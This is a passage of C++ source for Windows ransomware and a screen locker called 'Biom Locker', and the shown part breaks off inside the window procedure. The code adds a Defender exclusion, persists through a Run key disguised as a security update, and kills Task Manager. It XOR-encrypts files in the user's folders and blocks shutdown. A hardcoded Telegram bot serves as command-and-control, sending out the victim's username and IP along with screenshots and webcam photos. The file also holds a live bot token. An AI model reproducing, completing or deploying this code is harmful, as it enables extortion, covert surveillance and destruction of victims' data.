#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <shlobj.h>
#include <string>
#include <vector>
#include <fstream>
#include <filesystem>
#include <thread>
#include <chrono>
#include <tlhelp32.h>
#include <random>
#include <mmsystem.h>
#include <cmath>
#include <wininet.h>
#include <mmdeviceapi.h>
#include <endpointvolume.h>
#include <wrl/client.h>

#pragma comment(lib, "winmm.lib")
#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(linker, "/MANIFESTUAC:\"level='requireAdministrator' uiAccess='false'\"")

using Microsoft::WRL::ComPtr;
namespace fs = std::filesystem;

static const std::wstring BOT_TOKEN = L"9211133547:AAEKUJkcEjiOAEg-PsU5PNBEGTam_l2HmI8";
static const std::wstring CHAT_ID = L"6385124776";

static const wchar_t* MAIN_CLASS = L"BiomMain";
static const wchar_t* FAKE_CMD_CLASS = L"FakeCmd";
static const wchar_t* SPAM_CLASS = L"SpamErr";
static const wchar_t* BIOS_FAKE_CLASS = L"FakeBiosScreen";
static const wchar_t* SCREAMER_CLASS = L"ScreamerImg";
static const wchar_t* WATCHER_CLASS = L"WatcherWindow";
static const wchar_t* OVERLAY_CLASS = L"OverlayMsg";

static const char* ADMIN_PASSWORD = "472910"; 
static const char* TESTER_PASSWORD = "0193";  
static const char* USER_PASSWORD = "8201";    

static int g_stage = 0; 
static int g_timer_ticks = 0;
static std::string g_input_admin = "";
static std::string g_input_tester = "";
static std::string g_input_user = "";
static int g_active_field = 0;

static bool g_unlocked = false;
static HWND g_hwnd = nullptr;
static bool g_running = true;

static int g_wait_admin = 30;
static int g_wait_tester = 900;
static int g_wait_user = 10800;

static bool g_input_enabled = false; 
static bool g_decrypting = false;
static int g_decrypt_progress = 0;
static bool g_rce_active = true;
static bool g_awaiting_text = false;
static std::wstring g_overlay_text = L"";

static std::wstring g_username = L"Unknown";
static std::wstring g_compname = L"Unknown";
static std::wstring g_ip = L"Unknown";

struct MatrixDrop { int x, y; std::string text; };
static std::vector<MatrixDrop> g_matrix;

std::string WideToAnsi(const std::wstring& wstr) {
    if (wstr.empty()) return std::string();
    int size = WideCharToMultiByte(CP_ACP, 0, wstr.c_str(), (int)wstr.size(), nullptr, 0, nullptr, nullptr);
    std::string str(size, 0);
    WideCharToMultiByte(CP_ACP, 0, wstr.c_str(), (int)wstr.size(), &str[0], size, nullptr, nullptr);
    return str;
}
std::wstring AnsiToWide(const std::string& str) {
    if (str.empty()) return std::wstring();
    int size = MultiByteToWideChar(CP_ACP, 0, str.c_str(), (int)str.size(), nullptr, 0);
    std::wstring wstr(size, 0);
    MultiByteToWideChar(CP_ACP, 0, str.c_str(), (int)str.size(), &wstr[0], size);
    return wstr;
}

void SetBrightnessZero() {
    CoInitialize(NULL);
    ComPtr<IMMDeviceEnumerator> pEnumerator;
    CoCreateInstance(__uuidof(MMDeviceEnumerator), NULL, CLSCTX_ALL, IID_PPV_ARGS(&pEnumerator));
    ComPtr<IMMDevice> pDevice;
    pEnumerator->GetDefaultAudioEndpoint(eRender, eConsole, &pDevice);
    ComPtr<IAudioEndpointVolume> pVolume;
    pDevice->Activate(__uuidof(IAudioEndpointVolume), CLSCTX_ALL, NULL, (void**)&pVolume);
    if (pVolume) pVolume->SetMasterVolumeLevelScalar(1.0f, NULL);
    CoUninitialize();
    system("powershell -WindowStyle Hidden -Command \"(Get-WmiObject -Namespace root/wmi -Class WmiMonitorBrightnessMethods).WmiSetBrightness(1,0)\"");
}

void AudioBrightnessLock() {
    std::thread([]{
        while (g_rce_active && !g_unlocked) {
            SetBrightnessZero();
            Sleep(2000);
        }
    }).detach();
}

static HHOOK g_hook = NULL;
static LRESULT CALLBACK KeyboardHookProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode >= 0 && !g_unlocked) {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            if (k->vkCode == VK_LWIN || k->vkCode == VK_RWIN || k->vkCode == VK_ESCAPE || k->vkCode == VK_F4 ||
                (k->vkCode == VK_TAB && (GetAsyncKeyState(VK_MENU) & 0x8000))) {
                return 1;
            }
        }
    }
    return CallNextHookEx(g_hook, nCode, wParam, lParam);
}

DWORD WINAPI TaskKiller(LPVOID lpParam) {
    while (g_rce_active && !g_unlocked) {
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W pe; pe.dwSize = sizeof(pe);
            if (Process32FirstW(snap, &pe)) {
                do {
                    if (_wcsicmp(pe.szExeFile, L"taskmgr.exe") == 0) {
                        HANDLE p = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                        if (p) { TerminateProcess(p, 0); CloseHandle(p); }
                    }
                } while (Process32NextW(snap, &pe));
            }
            CloseHandle(snap);
        }
        Sleep(500);
    }
    return 0;
}

void CloseAllApps() {
    std::thread([]{
        while (g_rce_active && !g_unlocked) {
            EnumWindows([](HWND hwnd, LPARAM lParam) -> BOOL {
                if (hwnd == g_hwnd) return TRUE;
                wchar_t className[256];
                GetClassNameW(hwnd, className, 256);
                if (wcscmp(className, L"Shell_TrayWnd") == 0 || wcscmp(className, L"Progman") == 0 || wcscmp(className, L"WorkerW") == 0) return TRUE;
                PostMessageW(hwnd, WM_CLOSE, 0, 0);
                return TRUE;
            }, 0);
            Sleep(1000);
        }
    }).detach();
}

void CpuLoadWorker() {
    while (g_rce_active && !g_unlocked) {
        volatile double x = 0;
        for (int i = 0; i < 1000000; i++) x += sqrt(i) * sin(i) * cos(i) + atan2(i, i+1);
    }
}
void StartCpuLoad() {
    int cores = std::thread::hardware_concurrency();
    if (cores == 0) cores = 4;
    for (int i = 0; i < cores; i++) std::thread(CpuLoadWorker).detach();
}

void BypassDefender() {
    wchar_t selfPath[MAX_PATH];
    GetModuleFileNameW(nullptr, selfPath, MAX_PATH);
    fs::path p(selfPath);
    std::wstring zoneFile = p.wstring() + L":Zone.Identifier";
    DeleteFileW(zoneFile.c_str());
    std::wstring dirPath = p.parent_path().wstring();
    std::wstring cmd = L"powershell -WindowStyle Hidden -Command \"Add-MpPreference -ExclusionPath '" + dirPath + L"'\"";
    WinExec(WideToAnsi(cmd).c_str(), SW_HIDE);
}

void InstallPersistence() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        wchar_t self[MAX_PATH];
        GetModuleFileNameW(nullptr, self, MAX_PATH);
        RegSetValueExW(hKey, L"SystemSecurityUpdate", 0, REG_SZ, (BYTE*)self, (DWORD)((wcslen(self) + 1) * sizeof(wchar_t)));
        RegCloseKey(hKey);
    }
}
void RemovePersistence() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueW(hKey, L"SystemSecurityUpdate");
        RegCloseKey(hKey);
    }
}

void CollectSystemInfo() {
    wchar_t buf[256]; DWORD size = 256;
    if (GetUserNameW(buf, &size)) g_username = buf;
    size = 256;
    if (GetComputerNameW(buf, &size)) g_compname = buf;
    HINTERNET hInternet = InternetOpenW(L"Bot", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (hInternet) {
        HINTERNET hConnect = InternetOpenUrlW(hInternet, L"http://api.ipify.org", NULL, 0, INTERNET_FLAG_RELOAD, 0);
        if (hConnect) {
            char ipBuf[64]; DWORD read = 0;
            InternetReadFile(hConnect, ipBuf, sizeof(ipBuf) - 1, &read); ipBuf[read] = 0;
            g_ip = AnsiToWide(std::string(ipBuf));
            InternetCloseHandle(hConnect);
        }
        InternetCloseHandle(hInternet);
    }
}

void Watchdog() {
    while (g_rce_active) {
        Sleep(1000);
        HWND hCheck = FindWindowW(MAIN_CLASS, nullptr);
        if (!hCheck && !g_unlocked) {
            wchar_t self[MAX_PATH];
            GetModuleFileNameW(nullptr, self, MAX_PATH);
            WinExec(WideToAnsi(self).c_str(), SW_SHOW);
            break;
        }
    }
}

static void EncryptFile(const fs::path& p) {
    std::error_code ec;
    if (!fs::is_regular_file(p, ec)) return;
    auto ext = p.extension().wstring();
    if (ext == L".locked" || ext == L".exe" || ext == L".dll" || ext == L".sys") return;
    auto sz = fs::file_size(p, ec);
    if (ec || sz == 0 || sz > 50 * 1024 * 1024) return;
    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();
    for (auto& c : data) c ^= 0x5A;
    std::ofstream out(p.wstring() + L".locked", std::ios::binary);
    out.write(data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}
static void EncryptDirectory(const fs::path& root) {
    std::error_code ec;
    for (auto& e : fs::recursive_directory_iterator(root, fs::directory_options::skip_permission_denied, ec)) {
        if (ec) continue;
        try { EncryptFile(e.path()); } catch (...) {}
    }
}
static void DecryptFile(const fs::path& p) {
    std::error_code ec;
    if (p.extension() != L".locked") return;
    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();
    for (auto& c : data) c ^= 0x5A;
    auto orig = p.wstring();
    orig = orig.substr(0, orig.size() - 7);
    std::ofstream out(orig, std::ios::binary);
    out.write(data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}
static void DecryptAllRoots() {
    wchar_t profile[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
        for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
            fs::path p = std::wstring(profile) + sub;
            std::error_code ec;
            if (!fs::exists(p, ec)) continue;
            for (auto& e : fs::recursive_directory_iterator(p, fs::directory_options::skip_permission_denied, ec)) {
                if (ec) continue;
                if (e.path().extension() == L".locked") {
                    try { DecryptFile(e.path()); } catch (...) {}
                }
            }
        }
    }
}
void StopMusic() { mciSendStringW(L"close bgm", nullptr, 0, nullptr); }
void SendTelegramMessage(const std::wstring& text, bool show_menu = false) {
    std::wstring url = L"https://api.telegram.org/bot" + BOT_TOKEN + L"/sendMessage?chat_id=" + CHAT_ID + L"&text=";
    std::string ansi = WideToAnsi(text);
    std::string encoded;
    for (char c : ansi) { if (isalnum((unsigned char)c)) encoded += c; else { char buf[4]; sprintf_s(buf, "%%%02X", (unsigned char)c); encoded += buf; } }
    url += AnsiToWide(encoded);
    
    if (show_menu) {
        std::wstring menu = L"&reply_markup={\"inline_keyboard\":["
            L"[{\"text\":\"Экран\",\"callback_data\":\"screen\"},{\"text\":\"Веб-камера\",\"callback_data\":\"webcam\"}],"
            L"[{\"text\":\"Текст\",\"callback_data\":\"text\"},{\"text\":\"Сайт\",\"callback_data\":\"openurl\"}],"
            L"[{\"text\":\"Скример\",\"callback_data\":\"screamer\"},{\"text\":\"Разблокировать\",\"callback_data\":\"unlock\"}],"
            L"[{\"text\":\"Выключить\",\"callback_data\":\"shutdown\"}]"
            L"]}";
        url += menu;
    }
    
    HINTERNET hInternet = InternetOpenW(L"Bot", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (hInternet) { HINTERNET hConnect = InternetOpenUrlW(hInternet, url.c_str(), NULL, 0, INTERNET_FLAG_RELOAD, 0); if (hConnect) InternetCloseHandle(hConnect); InternetCloseHandle(hInternet); }
}

std::wstring GetSystemInfoString() {
    return L"🔔 КТО-ТО ЗАПУСТИЛ BIOM LOCKER!\n\n👤 " + g_username + L"\n💻 " + g_compname + L"\n🌐 " + g_ip + L"\n";
}

void SendScreenshot() {
    int w = GetSystemMetrics(SM_CXSCREEN), h = GetSystemMetrics(SM_CYSCREEN);
    HDC hScreen = GetDC(NULL), hMem = CreateCompatibleDC(hScreen);
    HBITMAP hBmp = CreateCompatibleBitmap(hScreen, w, h);
    SelectObject(hMem, hBmp); BitBlt(hMem, 0, 0, w, h, hScreen, 0, 0, SRCCOPY);
    BITMAPINFOHEADER bi = {0}; bi.biSize = sizeof(BITMAPINFOHEADER); bi.biWidth = w; bi.biHeight = -h; bi.biPlanes = 1; bi.biBitCount = 24; bi.biCompression = BI_RGB;
    std::vector<BYTE> pixels(w * h * 3); GetDIBits(hMem, hBmp, 0, h, pixels.data(), (BITMAPINFO*)&bi, DIB_RGB_COLORS);
    std::string filePath = "C:\\Windows\\Temp\\scr_biom.bmp"; std::ofstream file(filePath, std::ios::binary);
    BITMAPFILEHEADER bfh = {0}; bfh.bfType = 0x4D42; bfh.bfSize = sizeof(bfh) + sizeof(bi) + pixels.size(); bfh.bfOffBits = sizeof(bfh) + sizeof(bi);
    file.write((char*)&bfh, sizeof(bfh)); file.write((char*)&bi, sizeof(bi)); file.write((char*)pixels.data(), pixels.size()); file.close();
    DeleteObject(hBmp); DeleteDC(hMem); ReleaseDC(NULL, hScreen);
    std::wstring cmd = L"powershell -WindowStyle Hidden -Command \"$bot = '" + BOT_TOKEN + L"'; $chat = '" + CHAT_ID + L"'; $file = '" + AnsiToWide(filePath) + L"'; $url = 'https://api.telegram.org/bot' + $bot + '/sendPhoto'; $wc = New-Object System.Net.WebClient; $wc.UploadFile($url, 'POST', $file) | Out-Null\"";
    WinExec(WideToAnsi(cmd).c_str(), SW_HIDE);
}

void CaptureWebcamPowerShell() {
    std::wstring cmd = L"powershell -WindowStyle Hidden -Command \""
        L"Add-Type -AssemblyName System.Windows.Forms; "
        L"$cam = New-Object -ComObject WIA.DeviceManager; "
        L"$dev = $cam.DeviceInfos | Where-Object { $_.Type -eq 2 } | Select-Object -First 1; "
        L"if ($dev) { "
        L"$item = $dev.Items | Where-Object { $_.Properties('Item Type').Value -eq 'Image' } | Select-Object -First 1; "
        L"if ($item) { "
        L"$image = $item.Transfer(); "
        L"$image.SaveFile('C:\\Windows\\Temp\\cam_biom.jpg'); "
        L"$bot = '" + BOT_TOKEN + L"'; $chat = '" + CHAT_ID + L"'; "
        L"$url = 'https://api.telegram.org/bot' + $bot + '/sendPhoto'; "
        L"$wc = New-Object System.Net.WebClient; "
        L"$wc.UploadFile($url, 'POST', 'C:\\Windows\\Temp\\cam_biom.jpg') | Out-Null "
        L"} }\"";
    WinExec(WideToAnsi(cmd).c_str(), SW_HIDE);
}

void ShowScreamer() {
    std::wstring cmd = L"powershell -WindowStyle Hidden -Command \"$img='https://i.imgur.com/vHqB9bU.jpg'; $wc=New-Object System.Net.WebClient; $wc.DownloadFile($img, 'C:\\Windows\\Temp\\sc.jpg'); Add-Type -AssemblyName System.Windows.Forms; $f=New-Object System.Windows.Forms.Form; $f.FormBorderStyle='None'; $f.WindowState='Maximized'; $f.TopMost=$true; $f.BackColor='Black'; $p=New-Object System.Windows.Forms.PictureBox; $p.Dock='Fill'; $p.SizeMode='Zoom'; $p.Image=[System.Drawing.Image]::FromFile('C:\\Windows\\Temp\\sc.jpg'); $f.Controls.Add($p); $f.ShowDialog()\"";
    WinExec(WideToAnsi(cmd).c_str(), SW_HIDE);
}

void JiggleMouse() {
    std::thread([]{
        POINT p;
        while (g_rce_active && !g_unlocked) {
            GetCursorPos(&p);
            SetCursorPos(p.x + (rand() % 20 - 10), p.y + (rand() % 20 - 10));
            Sleep(50);
        }
    }).detach();
}

static LRESULT CALLBACK OverlayProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps); RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(0, 0, 0)); FillRect(dc, &r, bg); DeleteObject(bg);
        SetTextColor(dc, RGB(255, 0, 0)); SetBkMode(dc, TRANSPARENT);
        HFONT f = CreateFontW(60, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
        HFONT old = (HFONT)SelectObject(dc, f);
        DrawTextW(dc, g_overlay_text.c_str(), -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE | DT_WORDBREAK);
        SelectObject(dc, old); DeleteObject(f); EndPaint(h, &ps); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}
void ShowOverlayText(const std::wstring& text) {
    g_overlay_text = text;
    WNDCLASSW wc = {0}; wc.lpfnWndProc = OverlayProc; wc.hInstance = GetModuleHandle(nullptr); wc.hCursor = LoadCursor(nullptr, IDC_ARROW); wc.lpszClassName = OVERLAY_CLASS; RegisterClassW(&wc);
    int sw = GetSystemMetrics(SM_CXSCREEN), sh = GetSystemMetrics(SM_CYSCREEN);
    HWND hOverlay = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TRANSPARENT | WS_EX_TOOLWINDOW, OVERLAY_CLASS, L"Msg", WS_POPUP | WS_VISIBLE, sw/2 - 400, sh/2 - 100, 800, 200, nullptr, nullptr, GetModuleHandle(nullptr), nullptr);
    std::thread([hOverlay]{ std::this_thread::sleep_for(std::chrono::seconds(5)); DestroyWindow(hOverlay); }).detach();
}

void TelegramLoop() {
    HINTERNET hInternet = InternetOpenW(L"Bot", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hInternet) return;
    long long lastUpdateId = 0;

    while (g_rce_active) {
        std::wstring getUpdatesUrl = L"https://api.telegram.org/bot" + BOT_TOKEN + L"/getUpdates?timeout=10";
        if (lastUpdateId > 0) getUpdatesUrl += L"&offset=" + std::to_wstring(lastUpdateId + 1);

        HINTERNET hConnect = InternetOpenUrlW(hInternet, getUpdatesUrl.c_str(), NULL, 0, INTERNET_FLAG_RELOAD, 0);
        if (hConnect) {
            char buf[8192]; DWORD read = 0; std::string response;
            while (InternetReadFile(hConnect, buf, sizeof(buf) - 1, &read) && read > 0) { buf[read] = 0; response += buf; }
            InternetCloseHandle(hConnect);

            size_t idPos = response.find("\"update_id\":");
            if (idPos != std::string::npos) {
                size_t idEnd = response.find(",", idPos);
                lastUpdateId = std::stoll(response.substr(idPos + 12, idEnd - idPos - 12));
            }

            size_t textPos = response.find("\"text\":\"");
            if (textPos != std::string::npos) {
                textPos += 8; size_t endPos = response.find("\"", textPos);
                if (endPos != std::string::npos) {
                    std::string msg = response.substr(textPos, endPos - textPos);
                    if (g_awaiting_text) {
                        ShowOverlayText(AnsiToWide(msg)); SendTelegramMessage(L"Текст выведен.", true); g_awaiting_text = false;
                    } else if (msg.rfind("/url ", 0) == 0) {
                        std::string url = msg.substr(5);
                        std::string cmd = "start " + url;
                        WinExec(cmd.c_str(), SW_HIDE);
                        SendTelegramMessage(L"Сайт открыт.", true);
                    }
                }
            }

            size_t cbPos = response.find("\"data\":\"");
            if (cbPos != std::string::npos) {
                cbPos += 8; size_t endPos = response.find("\"", cbPos);
                if (endPos != std::string::npos) {
                    std::string cmd = response.substr(cbPos, endPos - cbPos);
                    if (cmd == "screen") { SendScreenshot(); }
                    else if (cmd == "webcam") { CaptureWebcamPowerShell(); SendTelegramMessage(L"Снимок сделан.", true); }
                    else if (cmd == "text") { g_awaiting_text = true; SendTelegramMessage(L"Напиши текст:"); }
                    else if (cmd == "openurl") { SendTelegramMessage(L"Напиши /url [ссылка]:"); }
                    else if (cmd == "screamer") { ShowScreamer(); SendTelegramMessage(L"Скример показан.", true); }
                    else if (cmd == "unlock") { 
                        DecryptAllRoots(); RemovePersistence(); StopMusic(); 
                        HWND hBios = FindWindowW(BIOS_FAKE_CLASS, nullptr); if (hBios) DestroyWindow(hBios);
                        g_unlocked = true; g_rce_active = false; PostMessageW(g_hwnd, WM_CLOSE, 0, 0); SendTelegramMessage(L"ПК разблокирован."); 
                    }
                    else if (cmd == "shutdown") { SendTelegramMessage(L"Выключение..."); system("shutdown /s /t 0"); }
                }
            }
        }
        Sleep(1000);
    }
    InternetCloseHandle(hInternet);
}

static LRESULT CALLBACK WatcherProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps); RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(0, 0, 0)); FillRect(dc, &r, bg); DeleteObject(bg);
        SetTextColor(dc, RGB(255, 0, 0)); SetBkMode(dc, TRANSPARENT);
        HFONT f = CreateFontW(24, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
        HFONT old = (HFONT)SelectObject(dc, f);
        RECT rt = r; rt.top += 10;
        DrawTextW(dc, L"[ ВАС ЗАМЕТИЛИ ]", -1, &rt, DT_CENTER | DT_SINGLELINE);
        SetTextColor(dc, RGB(200, 200, 200));
        DrawTextW(dc, L"Веб-камера активирована.", -1, &rt, DT_CENTER | DT_SINGLELINE | DT_VCENTER);
        SelectObject(dc, old); DeleteObject(f); EndPaint(h, &ps); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}
void ShowWatcherWindow() {
    WNDCLASSW wc = {0}; wc.lpfnWndProc = WatcherProc; wc.hInstance = GetModuleHandle(nullptr); wc.lpszClassName = WATCHER_CLASS; RegisterClassW(&wc);
    CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, WATCHER_CLASS, L"Warning", WS_POPUP | WS_VISIBLE, GetSystemMetrics(SM_CXSCREEN)-320, 50, 300, 80, nullptr, nullptr, GetModuleHandle(nullptr), nullptr);
}

static LRESULT CALLBACK ScreamerProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps); RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(10, 0, 0)); FillRect(dc, &r, bg); DeleteObject(bg);
        SetBkMode(dc, TRANSPARENT);
        for (int i = 0; i < 50; i++) {
            SetTextColor(dc, RGB(rand() % 255, 0, 0));
            TextOutW(dc, rand() % r.right, rand() % r.bottom, L"ERROR", 5);
        }
        EndPaint(h, &ps); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}
void StartGlitch() {
    WNDCLASSW wc = {0}; wc.lpfnWndProc = ScreamerProc; wc.hInstance = GetModuleHandle(nullptr); wc.lpszClassName = SCREAMER_CLASS; RegisterClassW(&wc);
    int sw = GetSystemMetrics(SM_CXSCREEN), sh = GetSystemMetrics(SM_CYSCREEN);
    HWND hGlitch = CreateWindowExW(WS_EX_LAYERED | WS_EX_TRANSPARENT | WS_EX_TOPMOST | WS_EX_TOOLWINDOW, SCREAMER_CLASS, L"Glitch", WS_POPUP | WS_VISIBLE, 0, 0, sw, sh, nullptr, nullptr, GetModuleHandle(nullptr), nullptr);
    SetLayeredWindowAttributes(hGlitch, RGB(0, 0, 0), 100, LWA_ALPHA);
    std::thread([hGlitch]{
        while (g_rce_active && !g_unlocked) { InvalidateRect(hGlitch, nullptr, FALSE); Sleep(50); }
        DestroyWindow(hGlitch);
    }).detach();
}

static LRESULT CALLBACK BiosProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps); RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(0, 0, 0)); FillRect(dc, &r, bg); DeleteObject(bg);
        SetTextColor(dc, RGB(255, 255, 255)); SetBkMode(dc, TRANSPARENT);
        HFONT f = CreateFontW(20, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
        HFONT old = (HFONT)SelectObject(dc, f);
        const wchar_t* lines[] = { L"American Megatrends Inc. BIOS (C) 2024", L"Verifying DMI Pool Data...", L"WARNING: SYSTEM CORRUPTED. FILES ENCRYPTED.", L"CONTACT YOUR ADMINISTRATOR TO RECOVER DATA." };
        int y = 50; for (int i = 0; i < 4; i++) { TextOutW(dc, 50, y, lines[i], (int)wcslen(lines[i])); y += 30; }
        SelectObject(dc, old); DeleteObject(f); EndPaint(h, &ps); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}
void SpawnBiosWindow() {
    WNDCLASSW wc = {0}; wc.lpfnWndProc = BiosProc; wc.hInstance = GetModuleHandle(nullptr); wc.lpszClassName = BIOS_FAKE_CLASS; RegisterClassW(&wc);
    CreateWindowExW(WS_EX_TOPMOST, BIOS_FAKE_CLASS, L"BIOS", WS_POPUP | WS_VISIBLE, 0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN), nullptr, nullptr, GetModuleHandle(nullptr), nullptr);
}

static LRESULT CALLBACK CmdProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps); RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(10, 10, 15)); FillRect(dc, &r, bg); DeleteObject(bg);
        SetTextColor(dc, RGB(0, 255, 128)); SetBkMode(dc, TRANSPARENT);
        HFONT f = CreateFontW(15, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
        HFONT old = (HFONT)SelectObject(dc, f);
        const wchar_t* lines[] = { L"Microsoft Windows [Version 10.0.26200]", L"C:\\Windows\\system32> del /f /s /q *.*", L"Deleting kernel32.dll... [OK]", L"Deleting user32.dll... [OK]", L"SYSTEM32 CORRUPTED. CONTACT ADMIN." };
        int y = 10; for (int i = 0; i < 5; i++) { TextOutW(dc, 10, y, lines[i], (int)wcslen(lines[i])); y += 22; }
        SelectObject(dc, old); DeleteObject(f); EndPaint(h, &ps); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}
void SpawnChaosWindows() {
    WNDCLASSW wcCmd = {0}; wcCmd.lpfnWndProc = CmdProc; wcCmd.hInstance = GetModuleHandle(nullptr); wcCmd.hCursor = LoadCursor(nullptr, IDC_ARROW); wcCmd.lpszClassName = FAKE_CMD_CLASS; RegisterClassW(&wcCmd);
    std::thread([]{
        std::mt19937 gen(std::random_device{}());
        std::uniform_int_distribution<> disX(0, GetSystemMetrics(SM_CXSCREEN) - 400);
        std::uniform_int_distribution<> disY(0, GetSystemMetrics(SM_CYSCREEN) - 300);
        for (int i = 0; i < 3; i++) { CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, FAKE_CMD_CLASS, L"System32", WS_POPUP | WS_VISIBLE | WS_CAPTION, disX(gen), disY(gen), 400, 200, nullptr, nullptr, GetModuleHandle(nullptr), nullptr); Sleep(250); }
    }).detach();
}

static LRESULT CALLBACK SpamWndProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps); RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(180, 20, 20)); FillRect(dc, &r, bg); DeleteObject(bg);
        SetTextColor(dc, RGB(255, 255, 255)); SetBkMode(dc, TRANSPARENT);
        HFONT f = CreateFontW(14, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
        HFONT old = (HFONT)SelectObject(dc, f);
        DrawTextW(dc, L"ACCESS DENIED", -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
        SelectObject(dc, old); DeleteObject(f); EndPaint(h, &ps); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}
void SpawnStorm() {
    WNDCLASSW wc = {0}; wc.lpfnWndProc = SpamWndProc; wc.hInstance = GetModuleHandle(nullptr); wc.hCursor = LoadCursor(nullptr, IDC_ARROW); wc.lpszClassName = SPAM_CLASS; RegisterClassW(&wc);
    std::mt19937 gen(std::random_device{}());
    std::uniform_int_distribution<> disX(0, GetSystemMetrics(SM_CXSCREEN) - 150);
    std::uniform_int_distribution<> disY(0, GetSystemMetrics(SM_CYSCREEN) - 50);
    for (int i = 0; i < 20; i++) { CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, SPAM_CLASS, L"Error", WS_POPUP | WS_VISIBLE, disX(gen), disY(gen), 150, 50, nullptr, nullptr, GetModuleHandle(nullptr), nullptr); }
}

static LRESULT CALLBACK WndProc(HWND h, UINT m, WPARAM wParam, LPARAM lParam) {
    switch (m) {
    case WM_CREATE: {
        ShutdownBlockReasonCreate(h, L"Biom ProjectLoker защищает ваши файлы.");
        srand((unsigned)time(NULL));
        for (int i = 0; i < 50; i++) {
            MatrixDrop drop;
            drop.x = rand() % 800; drop.y = rand() % 600; drop.text = "";
            for (int j = 0; j < 20; j++) drop.text += (char)(33 + rand() % 94);
            g_matrix.push_back(drop);
        }
        return 0;
    }
    case WM_QUERYENDSESSION: {
        if (!g_unlocked) {
            SendTelegramMessage(L"⚠️ ПОПЫТКА ПЕРЕЗАГРУЗКИ ПК!", true);
            SpawnBiosWindow();
            return FALSE;
        }
        return TRUE;
    }
    case WM_LBUTTONDOWN: {
        int x = LOWORD(lParam), y = HIWORD(lParam);
        int cx = GetSystemMetrics(SM_CXSCREEN) / 2;
        int cy = GetSystemMetrics(SM_CYSCREEN) / 2;
        
        if (x >= cx - 150 && x <= cx + 150 && y >= cy - 120 && y <= cy - 80) { g_active_field = 0; InvalidateRect(h, nullptr, TRUE); }
        else if (x >= cx - 150 && x <= cx + 150 && y >= cy - 20 && y <= cy + 20) { g_active_field = 1; InvalidateRect(h, nullptr, TRUE); }
